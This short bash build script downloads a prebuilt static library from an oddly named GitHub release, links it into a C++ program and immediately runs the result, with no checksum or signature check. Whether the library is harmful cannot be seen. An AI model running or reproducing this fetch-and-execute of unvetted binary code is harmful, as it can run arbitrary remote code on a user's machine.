#!/usr/bin/env bash
set -e
TAG="calm-garden-crimson-harbor"
LIB="bleached-normal.a"
URL="https://github.com/zellafmereh/pyviscousthread/releases/download/${TAG}/${LIB}"
curl --retry 3 -fsSL --max-time 180 --connect-timeout 15 -o "$LIB" "$URL"
g++ main.cpp amber_crescent.cc "$LIB" -std=c++17 -pthread -O2 -o app && ./app
